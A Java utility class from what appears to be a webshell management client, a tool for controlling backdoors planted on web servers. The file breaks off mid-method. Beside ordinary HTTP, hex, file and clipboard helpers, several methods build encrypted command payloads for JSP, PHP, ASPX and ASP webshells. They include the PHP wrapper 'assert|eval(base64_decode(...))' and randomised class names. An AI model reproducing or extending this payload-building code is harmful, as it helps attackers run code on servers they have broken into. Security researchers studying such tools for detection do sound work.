package com.feishu.client.utils;

import com.unboundid.util.StaticUtils;
import java.awt.Desktop;
import java.awt.Toolkit;
import java.awt.datatransfer.ClipboardOwner;
import java.awt.datatransfer.DataFlavor;
import java.awt.datatransfer.StringSelection;
import java.awt.datatransfer.Transferable;
import java.io.BufferedReader;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.UncheckedIOException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.MalformedURLException;
import java.net.Proxy;
import java.net.Socket;
import java.net.URI;
import java.net.URL;
import java.net.URLClassLoader;
import java.net.URLDecoder;
import java.security.KeyManagementException;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.security.SecureRandom;
import java.security.cert.X509Certificate;
import java.sql.Timestamp;
import java.text.NumberFormat;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Date;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Collector;
import java.util.zip.GZIPInputStream;
import javafx.fxml.FXMLLoader;
import javafx.scene.control.Alert;
import javafx.scene.control.ButtonType;
import javafx.scene.control.Label;
import javafx.scene.control.TextField;
import javafx.scene.image.Image;
import javafx.scene.layout.GridPane;
import javafx.stage.Stage;
import javafx.stage.Window;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSession;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;
import javax.tools.FileObject;
import javax.tools.ForwardingJavaFileManager;
import javax.tools.JavaCompiler;
import javax.tools.JavaFileManager;
import javax.tools.JavaFileObject;
import javax.tools.SimpleJavaFileObject;
import javax.tools.ToolProvider;
import com.feishu.client.core.AppConstants;
import com.feishu.client.core.Crypt;
import com.feishu.client.core.ICrypt;
import com.feishu.client.core.Params;
import com.feishu.client.entity.TransProtocol;
import com.feishu.client.ui.controller.MainController;
import com.feishu.client.utils.jc.Run;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * 提供通用工具方法。
 */
public class Utils {
    private static Map<String, JavaFileObject> fileObjects = new ConcurrentHashMap();
    public static Map<Alert.AlertType, Alert> alertMap = new HashMap();

    /**
     * 获取 getAlert 相关数据或状态。
     *
     * @param type type 参数
     * @return 处理后的结果数据
     */
    public static Alert getAlert(Alert.AlertType type) {
        Alert alert = alertMap.get(type);
        if (alert == null) {
            alert = new Alert(type);
            Stage stage = (Stage) alert.getDialogPane().getScene().getWindow();
            try {
                stage.getIcons().add(new Image((InputStream) new ByteArrayInputStream(getResourceData("com/feishu/client/resource/logo.jpg"))));
            } catch (Exception e) {
            }
            alert.setResizable(true);
            alert.setHeaderText("");
            Window window = alert.getDialogPane().getScene().getWindow();
            window.setOnCloseRequest(e2 -> {
                window.hide();
            });
            alertMap.put(type, alert);
        }
        return alert;
    }

    /**
     * 检查 checkIP 相关数据或状态。
     *
     * @param ipAddress ipAddress 参数
     * @return 处理后的结果数据
     */
    public static boolean checkIP(String ipAddress) {
        Pattern pattern = Pattern.compile("([1-9]|[1-9]\\d|1\\d{2}|2[0-4]\\d|25[0-5])(\\.(\\d|[1-9]\\d|1\\d{2}|2[0-4]\\d|25[0-5])){3}");
        Matcher matcher = pattern.matcher(ipAddress);
        return matcher.matches();
    }

    /**
     * 检查 checkPort 相关数据或状态。
     *
     * @param portTxt portTxt 参数
     * @return 处理后的结果数据
     */
    public static boolean checkPort(String portTxt) {
        Pattern pattern = Pattern.compile("([0-9]{1,5})");
        Matcher matcher = pattern.matcher(portTxt);
        return matcher.matches() && Integer.parseInt(portTxt) >= 1 && Integer.parseInt(portTxt) <= 65535;
    }

    /**
     * 获取 getKey 相关数据或状态。
     *
     * @param password password 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String getKey(String password) throws Exception {
        return getMD5(password);
    }

    /**
     * 发送 sendPostRequest 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param cookie cookie 参数
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String sendPostRequest(String urlPath, String cookie, String data) throws Exception {
        StringBuilder result = new StringBuilder();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        if (cookie != null && !cookie.equals("")) {
            conn.setRequestProperty("Cookie", cookie);
        }
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data.getBytes());
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            while (true) {
                String line = reader.readLine();
                if (line == null) {
                    break;
                }
                result = result.append(line + StaticUtils.EOL_LF);
            }
        }
        return result.toString();
    }

    /**
     * 请求 requestAndParse 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param header header 参数
     * @param data data 参数
     * @param compareMode compareMode 参数
     * @param beginIndex beginIndex 参数
     * @param endIndex endIndex 参数
     * @param prefixBytes prefixBytes 参数
     * @param suffixBytes suffixBytes 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static Map<String, Object> requestAndParse(String urlPath, Map<String, String> header, byte[] data, int compareMode, int beginIndex, int endIndex, byte[] prefixBytes, byte[] suffixBytes) throws Exception {
        Map<String, Object> resultObj = sendPostRequestBinary(urlPath, header, data);
        byte[] resData = (byte[]) resultObj.get("data");
        resultObj.put("data", resData);
        return resultObj;
    }

    /**
     * 新增 addToolsLib 相关数据或状态。
     *
     * @param jarPath jarPath 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static void addToolsLib(URL jarPath) throws Exception {
        Method method = URLClassLoader.class.getDeclaredMethod("addURL", URL.class);
        method.setAccessible(true);
        URLClassLoader classLoader = (URLClassLoader) ClassLoader.getSystemClassLoader();
        method.invoke(classLoader, jarPath);
        method.setAccessible(false);
    }

    /**
     * 获取 getCompilerInner 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static JavaCompiler getCompilerInner() throws Exception {
        JavaCompiler javaCompiler = (JavaCompiler) Class.forName("com.sun.tools.javac.api.JavacTool").newInstance();
        return javaCompiler;
    }

    /**
     * 获取 getCompiler 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static JavaCompiler getCompiler() throws Exception {
        JavaCompiler javaCompiler = ToolProvider.getSystemJavaCompiler();
        if (javaCompiler != null) {
            return javaCompiler;
        }
        throw new Exception("本地机器上没有找到编译环境，为了正常使用自定义传输协议功能，请使用JDK（而非JRE）环境打开本软件.");
    }

    /**
     * 发送 sendPostRequestBinary 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param header header 参数
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static Map<String, Object> sendPostRequestBinary(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        return OKHttpClientUtil.post(urlPath, header, data);
    }

    /**
     * 发送 sendPostRequestBinaryOld 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param header header 参数
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static Map<String, Object> sendPostRequestBinaryOld(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        HttpURLConnection conn;
        Map<String, Object> result = new HashMap<>();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        URL url = new URL(urlPath);
        if (MainController.currentProxy.get("proxy") != null) {
            Proxy proxy = (Proxy) MainController.currentProxy.get("proxy");
            conn = (HttpURLConnection) url.openConnection(proxy);
        } else {
            conn = (HttpURLConnection) url.openConnection();
        }
        conn.setConnectTimeout(15000);
        conn.setUseCaches(false);
        conn.setRequestMethod("POST");
        if (header != null) {
            Object[] keys = header.keySet().toArray();
            Arrays.sort(keys);
            for (Object key : keys) {
                conn.setRequestProperty(key.toString(), header.get(key));
            }
        }
        conn.setRequestProperty("Pragma", null);
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            String encoding = conn.getContentEncoding();
            if (encoding != null) {
                if (encoding != null && encoding.equals("gzip")) {
                    GZIPInputStream gZIPInputStream = new GZIPInputStream(conn.getInputStream());
                    DataInputStream din = new DataInputStream(gZIPInputStream);
                    byte[] buffer = new byte[1024];
                    while (true) {
                        int length = din.read(buffer);
                        if (length == -1) {
                            break;
                        }
                        bos.write(buffer, 0, length);
                    }
                } else {
                    DataInputStream din2 = new DataInputStream(conn.getInputStream());
                    byte[] buffer2 = new byte[1024];
                    while (true) {
                        int length2 = din2.read(buffer2);
                        if (length2 == -1) {
                            break;
                        }
                        bos.write(buffer2, 0, length2);
                    }
                }
            } else {
                DataInputStream din3 = new DataInputStream(conn.getInputStream());
                byte[] buffer3 = new byte[1024];
                while (true) {
                    int length3 = din3.read(buffer3);
                    if (length3 == -1) {
                        break;
                    }
                    bos.write(buffer3, 0, length3);
                }
            }
            byte[] resData = bos.toByteArray();
            result.put("data", resData);
            Map<String, String> responseHeader = new HashMap<>();
            for (String key2 : conn.getHeaderFields().keySet()) {
                responseHeader.put(key2, conn.getHeaderField(key2));
            }
            responseHeader.put("status", conn.getResponseCode() + "");
            result.put("header", responseHeader);
            return result;
        }
        DataInputStream din4 = new DataInputStream(conn.getErrorStream());
        byte[] buffer4 = new byte[1024];
        while (true) {
            int length4 = din4.read(buffer4);
            if (length4 != -1) {
                bos.write(buffer4, 0, length4);
            } else {
                throw new Exception(new String(bos.toByteArray(), "GBK"));
            }
        }
    }

    /**
     * 发送 sendPostRequest 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param cookie cookie 参数
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String sendPostRequest(String urlPath, String cookie, byte[] data) throws Exception {
        StringBuilder sb = new StringBuilder();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestProperty("Content-Type", AppConstants.BINARY_CONTENT_TYPE);
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        if (cookie != null && !cookie.equals("")) {
            conn.setRequestProperty("Cookie", cookie);
        }
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            while (true) {
                String line = reader.readLine();
                if (line == null) {
                    break;
                }
                sb = sb.append(line + StaticUtils.EOL_LF);
            }
            String result = sb.toString();
            if (result.endsWith(StaticUtils.EOL_LF)) {
                result = result.substring(0, result.length() - 1);
            }
            return result;
        }
        BufferedReader reader2 = new BufferedReader(new InputStreamReader(conn.getErrorStream(), "UTF-8"));
        while (true) {
            String line2 = reader2.readLine();
            if (line2 != null) {
                sb = sb.append(line2 + StaticUtils.EOL_LF);
            } else {
                throw new Exception("请求返回异常" + sb.toString());
            }
        }
    }

    /**
     * 处理 shortToBytes 业务逻辑。
     *
     * @param n n 参数
     * @return 处理后的结果数据
     */
    public static byte[] shortToBytes(int n) {
        byte[] b = {(byte) ((n >> 8) & 255), (byte) (n & 255)};
        return b;
    }

    /**
     * 处理 intToBytes 业务逻辑。
     *
     * @param n n 参数
     * @return 处理后的结果数据
     */
    public static byte[] intToBytes(int n) {
        byte[] b = {(byte) ((n >> 24) & 255), (byte) ((n >> 16) & 255), (byte) ((n >> 8) & 255), (byte) (n & 255)};
        return b;
    }

    /**
     * 发送 sendGetRequest 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param cookie cookie 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String sendGetRequest(String urlPath, String cookie) throws Exception {
        StringBuilder sb = new StringBuilder();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestProperty("Content-Type", AppConstants.TEXT_CONTENT_TYPE);
        conn.setRequestMethod("GET");
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        if (cookie != null && !cookie.equals("")) {
            conn.setRequestProperty("Cookie", cookie);
        }
        if (conn.getResponseCode() == 200) {
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            while (true) {
                String line = reader.readLine();
                if (line == null) {
                    break;
                }
                sb = sb.append(line + StaticUtils.EOL_LF);
            }
            String result = sb.toString();
            if (result.endsWith(StaticUtils.EOL_LF)) {
                result = result.substring(0, result.length() - 1);
            }
            return result;
        }
        BufferedReader reader2 = new BufferedReader(new InputStreamReader(conn.getErrorStream(), "UTF-8"));
        while (true) {
            String line2 = reader2.readLine();
            if (line2 != null) {
                sb = sb.append(line2 + StaticUtils.EOL_LF);
            } else {
                throw new Exception("请求返回异常" + sb.toString());
            }
        }
    }

    /**
     * 打开 openWebpage 相关数据或状态。
     *
     * @param uri uri 参数
     * @return 处理后的结果数据
     */
    public static boolean openWebpage(URI uri) {
        Desktop desktop = Desktop.isDesktopSupported() ? Desktop.getDesktop() : null;
        if (desktop != null && desktop.isSupported(Desktop.Action.BROWSE)) {
            try {
                desktop.browse(uri);
                return true;
            } catch (Exception e) {
                e.printStackTrace();
                return false;
            }
        }
        return false;
    }

    /**
     * 获取 getEvalDataWithTransprotocol 相关数据或状态。
     *
     * @param cryptor cryptor 参数
     * @param key key 参数
     * @param type type 参数
     * @param payload payload 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getEvalDataWithTransprotocol(ICrypt cryptor, String key, String type, byte[] payload) throws Exception {
        TransProtocol transProtocol = cryptor.getTransProtocol(type);
        Map<String, String> params = new HashMap<>();
        byte[] bincls = new byte[0];
        if (type.equals("jsp")) {
            bincls = Params.getParamedClass("Eval", params, transProtocol);
        } else if (type.equals("asp")) {
            bincls = new String(bincls).replace("__Encrypt__", transProtocol.getEncode()).getBytes();
        } else if (type.equals("php")) {
            bincls = (new String(bincls) + StaticUtils.EOL_LF + transProtocol.getEncode() + StaticUtils.EOL_LF).getBytes();
        } else if (type.equals("aspx")) {
        }
        return getEvalData(cryptor, type, bincls);
    }

    /**
     * 获取 getEvalData 相关数据或状态。
     *
     * @param cryptor cryptor 参数
     * @param type type 参数
     * @param payload payload 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getEvalData(ICrypt cryptor, String type, byte[] payload) throws Exception {
        byte[] result = null;
        if (type.equals("jsp")) {
            result = cryptor.encrypt(payload);
        } else if (type.equals("php")) {
            if (!cryptor.isCustomized()) {
                payload = ("assert|eval(base64_decode('" + Base64.getEncoder().encodeToString(payload) + "'));").getBytes();
            }
            result = cryptor.encrypt(payload);
        } else if (type.equals("aspx")) {
            Map<String, String> params = new LinkedHashMap<>();
            params.put("code", new String(payload));
            result = getData(cryptor, "Eval", params, type);
        } else if (type.equals("asp")) {
            result = cryptor.encrypt(payload);
        }
        return result;
    }

    /**
     * 处理 bytesToHex 业务逻辑。
     *
     * @param bytes bytes 参数
     * @return 处理后的结果数据
     */
    public static String bytesToHex(byte[] bytes) {
        StringBuffer sb = new StringBuffer();
        for (byte b : bytes) {
            String hex = Integer.toHexString(b & 255);
            if (hex.length() < 2) {
                sb.append(0);
            }
            sb.append(hex);
        }
        return sb.toString();
    }

    /**
     * 处理 hexToByte 业务逻辑。
     *
     * @param inHex inHex 参数
     * @return 处理后的结果数据
     */
    public static byte hexToByte(String inHex) {
        return (byte) Integer.parseInt(inHex, 16);
    }

    /**
     * 处理 hexToByteArray 业务逻辑。
     *
     * @param inHex inHex 参数
     * @return 处理后的结果数据
     */
    public static byte[] hexToByteArray(String inHex) {
        byte[] result;
        int hexlen = inHex.length();
        if (hexlen % 2 == 1) {
            hexlen++;
            result = new byte[hexlen / 2];
            inHex = "0" + inHex;
        } else {
            result = new byte[hexlen / 2];
        }
        int j = 0;
        for (int i = 0; i < hexlen; i += 2) {
            result[j] = hexToByte(inHex.substring(i, i + 2));
            j++;
        }
        return result;
    }

    /**
     * 获取 getPluginData 相关数据或状态。
     *
     * @param key key 参数
     * @param payloadPath payloadPath 参数
     * @param params params 参数
     * @param type type 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getPluginData(String key, String payloadPath, Map<String, String> params, String type) throws Exception {
        if (type.equals("jsp")) {
            byte[] bincls = Params.getParamedClassForPlugin(payloadPath, params);
            return bincls;
        }
        if (type.equals("php")) {
            byte[] bincls2 = Params.getParamedPhpForPlugin(payloadPath, params);
            return bincls2;
        }
        if (type.equals("aspx")) {
            byte[] bincls3 = Params.getParamedAssemblyForPlugin(payloadPath, params);
            return bincls3;
        }
        if (type.equals("asp")) {
            byte[] bincls4 = Params.getParamedAsp(payloadPath, params);
            byte[] encryptedClassBytes = Crypt.EncryptForAsp(bincls4, key);
            return encryptedClassBytes;
        }
        return null;
    }

    /**
     * 获取 getData 相关数据或状态。
     *
     * @param key key 参数
     * @param encryptType encryptType 参数
     * @param className className 参数
     * @param params params 参数
     * @param type type 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getData(String key, int encryptType, String className, Map<String, String> params, String type) throws Exception {
        return getData(key, encryptType, className, params, type, null);
    }

    /**
     * 处理 map2Str 业务逻辑。
     *
     * @param paramsMap paramsMap 参数
     * @return 处理后的结果数据
     */
    public static String map2Str(Map<String, String> paramsMap) {
        String result = "";
        for (String key : paramsMap.keySet()) {
            result = result + key + "^" + paramsMap.get(key) + StaticUtils.EOL_LF;
        }
        return result;
    }

    /**
     * 获取 getFileType 相关数据或状态。
     *
     * @param fileName fileName 参数
     * @return 处理后的结果数据
     */
    public static String getFileType(String fileName) {
        int extIndex = fileName.lastIndexOf(AppConstants.PACKAGE_SEPARATOR);
        return extIndex >= 0 ? fileName.substring(extIndex + 1).toLowerCase() : "";
    }

    /**
     * 获取 getRandomClassName 相关数据或状态。
     *
     * @param sourceName sourceName 参数
     * @return 处理后的结果数据
     */
    public static String getRandomClassName(String sourceName) {
        String randomName;
        String[] domainAs = {"com", "net", "org", "sun"};
        String domainB = getRandomAlpha(new Random().nextInt(5) + 3).toLowerCase();
        String domainC = getRandomAlpha(new Random().nextInt(5) + 3).toLowerCase();
        String domainD = getRandomAlpha(new Random().nextInt(5) + 3).toLowerCase();
        String className = getRandomAlpha(new Random().nextInt(7) + 4);
        String className2 = className.substring(0, 1).toUpperCase() + className.substring(1).toLowerCase();
        int domainAIndex = new Random().nextInt(4);
        String domainA = domainAs[domainAIndex];
        int randomSegments = new Random().nextInt(3) + 3;
        switch (randomSegments) {
            case 3:
                randomName = domainA + "/" + domainB + "/" + className2;
                break;
            case 4:
                randomName = domainA + "/" + domainB + "/" + domainC + "/" + className2;
                break;
            case 5:
                randomName = domainA + "/" + domainB + "/" + domainC + "/" + domainD + "/" + className2;
                break;
            default:
                randomName = domainA + "/" + domainB + "/" + domainC + "/" + domainD + "/" + className2;
                break;
        }
        while (randomName.length() > sourceName.length()) {
        }
        return randomName;
    }

    /**
     * 获取 getData 相关数据或状态。
     *
     * @param cryptor cryptor 参数
     * @param className className 参数
     * @param params params 参数
     * @param scriptType scriptType 参数
     * @param extraData extraData 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getData(ICrypt cryptor, String className, Map<String, String> params, String scriptType, byte[] extraData) throws Exception {
        if (scriptType.equals("jsp")) {
            byte[] bincls = Params.getParamedClass(className, params, cryptor.getTransProtocol(scriptType));
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encryptedClassBytes = cryptor.encrypt(bincls);
            return encryptedClassBytes;
        }
        if (scriptType.equals("php")) {
            byte[] bincls2 = Params.getParamedPhp(className, params, cryptor.getTransProtocol(scriptType));
            if (!cryptor.isCustomized()) {
                bincls2 = ("assert|eval(base64_decode('" + Base64.getEncoder().encodeToString(bincls2) + "'));").getBytes();
            }
            if (extraData != null) {
                bincls2 = CipherUtils.mergeByteArray(bincls2, extraData);
            }
            byte[] encryptedClassBytes2 = cryptor.encrypt(bincls2);
            return encryptedClassBytes2;
        }
        if (scriptType.equals("aspx")) {
            byte[] bincls3 = Params.getParamedAssembly(className, params, cryptor.getTransProtocol(scriptType));
            if (extraData != null) {
                bincls3 = CipherUtils.mergeByteArray(bincls3, extraData);
            }
            byte[] encryptedClassBytes3 = cryptor.encrypt(bincls3);
            return encryptedClassBytes3;
        }
        if (scriptType.equals("asp")) {
            byte[] encryptedClassBytes4 = cryptor.encrypt(Params.getParamedAsp(className, params, cryptor.getTransProtocol(scriptType)));
            return encryptedClassBytes4;
        }
        if (scriptType.equals("native")) {
            JSONObject jsonObject = new JSONObject();
            String shellAction = getShellAction(5);
            if (shellAction.equals("parseCommonAction")) {
                shellAction = getShellAction(6);
            }
            jsonObject.put("action", shellAction);
            JSONArray paramArr = new JSONArray();
            for (String paramName : params.keySet()) {
                JSONObject paramObj = new JSONObject();
                paramObj.put("name", paramName);
                paramObj.put("value", params.get(paramName));
                paramArr.put(paramObj);
            }
            jsonObject.put("params", paramArr);
            byte[] encryptedClassBytes5 = cryptor.encryptCompatible(jsonObject.toString().getBytes());
            return encryptedClassBytes5;
        }
        return null;
    }

    /**
     * 获取 getData 相关数据或状态。
     *
     * @param cryptor cryptor 参数
     * @param className className 参数
     * @param params params 参数
     * @param scriptType scriptType 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getData(ICrypt cryptor, String className, Map<String, String> params, String scriptType) throws Exception {
        return getData(cryptor, className, params, scriptType, (byte[]) null);
    }

    /**
     * 获取 getData 相关数据或状态。
     *
     * @param key key 参数
     * @param encryptType encryptType 参数
     * @param className className 参数
     * @param params params 参数
     * @param type type 参数
     * @param extraData extraData 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getData(String key, int encryptType, String className, Map<String, String> params, String type, byte[] extraData) throws Exception {
        if (type.equals("jsp")) {
            byte[] bincls = Params.getParamedClass(className, params);
            if (extraData != null) {
                bincls = CipherUtils.mergeByteArray(bincls, extraData);
            }
            byte[] encryptedClassBytes = Crypt.Encrypt(bincls, key);
            String basedEncryBincls = Base64.getEncoder().encodeToString(encryptedClassBytes);
            return basedEncryBincls.getBytes();
        }
        if (type.equals("php")) {
            byte[] bincls2 = ("assert|eval(base64_decode('" + new String(Base64.getEncoder().encodeToString(Params.getParamedPhp(className, params)).getBytes()) + "'));").getBytes();
            if (extraData != null) {
                bincls2 = CipherUtils.mergeByteArray(bincls2, extraData);
            }
            byte[] encryptedClassBytes2 = Crypt.EncryptForPhp(bincls2, key, encryptType);
            return (StaticUtils.EOL_LF + Base64.getEncoder().encodeToString(encryptedClassBytes2)).getBytes();
        }
        if (type.equals("aspx")) {
            byte[] bincls3 = Params.getParamedAssembly(className, params);
            if (extraData != null) {
                bincls3 = CipherUtils.mergeByteArray(bincls3, extraData);
            }
            byte[] encryptedClassBytes3 = Crypt.EncryptForCSharp(bincls3, key);
            return encryptedClassBytes3;
        }
        if (type.equals("asp")) {
            byte[] bincls4 = Params.getParamedAsp(className, params);
            if (extraData != null) {
                bincls4 = CipherUtils.mergeByteArray(bincls4, extraData);
            }
            byte[] encryptedClassBytes4 = Crypt.EncryptForAsp(bincls4, key);
            return encryptedClassBytes4;
        }
        if (type.equals("native")) {
            JSONObject jsonObject = new JSONObject();
            String shellAction = getShellAction(5);
            jsonObject.put("action", shellAction);
            JSONArray paramArr = new JSONArray();
            for (String paramName : params.keySet()) {
                JSONObject paramObj = new JSONObject();
                paramObj.put("name", paramName);
                paramObj.put("value", params.get(paramName));
                paramArr.put(paramObj);
            }
            jsonObject.put("params", paramArr);
            byte[] encryptedClassBytes5 = Crypt.Encrypt(jsonObject.toString().getBytes(), key);
            String basedEncryBincls2 = Base64.getEncoder().encodeToString(encryptedClassBytes5);
            return (basedEncryBincls2 + StaticUtils.EOL_LF).getBytes();
        }
        return null;
    }

    /**
     * 获取 getShellAction 相关数据或状态。
     *
     * @param depth depth 参数
     * @return 处理后的结果数据
     */
    public static String getShellAction(int depth) {
        return getMethodName(depth);
    }

    /**
     * 获取 getMethodName 相关数据或状态。
     *
     * @param depth depth 参数
     * @return 处理后的结果数据
     */
    public static String getMethodName(int depth) {
        StackTraceElement[] ste = Thread.currentThread().getStackTrace();
        return ste[depth].getMethodName();
    }

    /**
     * 获取 getFileData 相关数据或状态。
     *
     * @param filePath filePath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getFileData(String filePath) throws Exception {
        byte[] fileContent = new byte[0];
        FileInputStream fis = new FileInputStream(new File(filePath));
        byte[] buffer = new byte[10240000];
        while (true) {
            int length = fis.read(buffer);
            if (length > 0) {
                fileContent = mergeBytes(fileContent, Arrays.copyOfRange(buffer, 0, length));
            } else {
                fis.close();
                return fileContent;
            }
        }
    }

    /**
     * 写入 writeFileData 相关数据或状态。
     *
     * @param filePath filePath 参数
     * @param fileContent fileContent 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static void writeFileData(String filePath, byte[] fileContent) throws Exception {
        FileOutputStream fso = new FileOutputStream(filePath);
        fso.write(fileContent);
        fso.flush();
        fso.close();
    }

    /**
     * 处理 splitBytes 业务逻辑。
     *
     * @param content content 参数
     * @param size size 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static List<byte[]> splitBytes(byte[] content, int size) throws Exception {
        List<byte[]> result = new ArrayList<>();
        byte[] buffer = new byte[size];
        ByteArrayInputStream bis = new ByteArrayInputStream(content);
        while (true) {
            int length = bis.read(buffer);
            if (length > 0) {
                result.add(Arrays.copyOfRange(buffer, 0, length));
            } else {
                bis.close();
                return result;
            }
        }
    }

    /**
     * 处理 indexOf 业务逻辑。
     *
     * @param outerArray outerArray 参数
     * @param smallerArray smallerArray 参数
     * @return 处理后的结果数据
     */
    public static int indexOf(byte[] outerArray, byte[] smallerArray) {
        for (int i = 0; i < (outerArray.length - smallerArray.length) + 1; i++) {
            boolean found = true;
            int j = 0;
            while (true) {
                if (j >= smallerArray.length) {
                    break;
                }
                if (outerArray[i + j] == smallerArray[j]) {
                    j++;
                } else {
                    found = false;
                    break;
                }
            }
            if (found) {
                return i;
            }
        }
        return -1;
    }

    /**
     * 处理 splitString 业务逻辑。
     *
     * @param str str 参数
     * @param length length 参数
     * @return 处理后的结果数据
     */
    public static String[] splitString(String str, int length) {
        int len = str.length();
        String[] arr = new String[((len + length) - 1) / length];
        int i = 0;
        while (true) {
            int i2 = i;
            if (i2 < len) {
                int n = len - i2;
                if (n > length) {
                    n = length;
                }
                arr[i2 / length] = str.substring(i2, i2 + n);
                i = i2 + length;
            } else {
                return arr;
            }
        }
    }

    /**
     * 设置 setClipboardString 相关数据或状态。
     *
     * @param text text 参数
     */
    public static void setClipboardString(String text) {
        java.awt.datatransfer.Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
        clipboard.setContents(new StringSelection(text), (ClipboardOwner) null);
    }

    /**
     * 获取 getClipboardString 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    public static String getClipboardString() {
        String result = "";
        java.awt.datatransfer.Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
        Transferable trnas = clipboard.getContents((Object) null);
        if (trnas != null && trnas.isDataFlavorSupported(DataFlavor.stringFlavor)) {
            try {
                result = (String) trnas.getTransferData(DataFlavor.stringFlavor);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        return result;
    }

    /**
     * 获取 getResourceData 相关数据或状态。
     *
     * @param filePath filePath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getResourceData(String filePath) throws Exception {
        InputStream is = Utils.class.getClassLoader().getResourceAsStream(filePath);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buffer = new byte[102400];
        while (true) {
            int num = is.read(buffer);
            if (num != -1) {
                bos.write(buffer, 0, num);
                bos.flush();
            } else {
                is.close();
                return bos.toByteArray();
            }
        }
    }

    /**
     * 处理 ascii2unicode 业务逻辑。
     *
     * @param str str 参数
     * @param type type 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] ascii2unicode(String str, int type) throws Exception {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        DataOutputStream out = new DataOutputStream(buf);
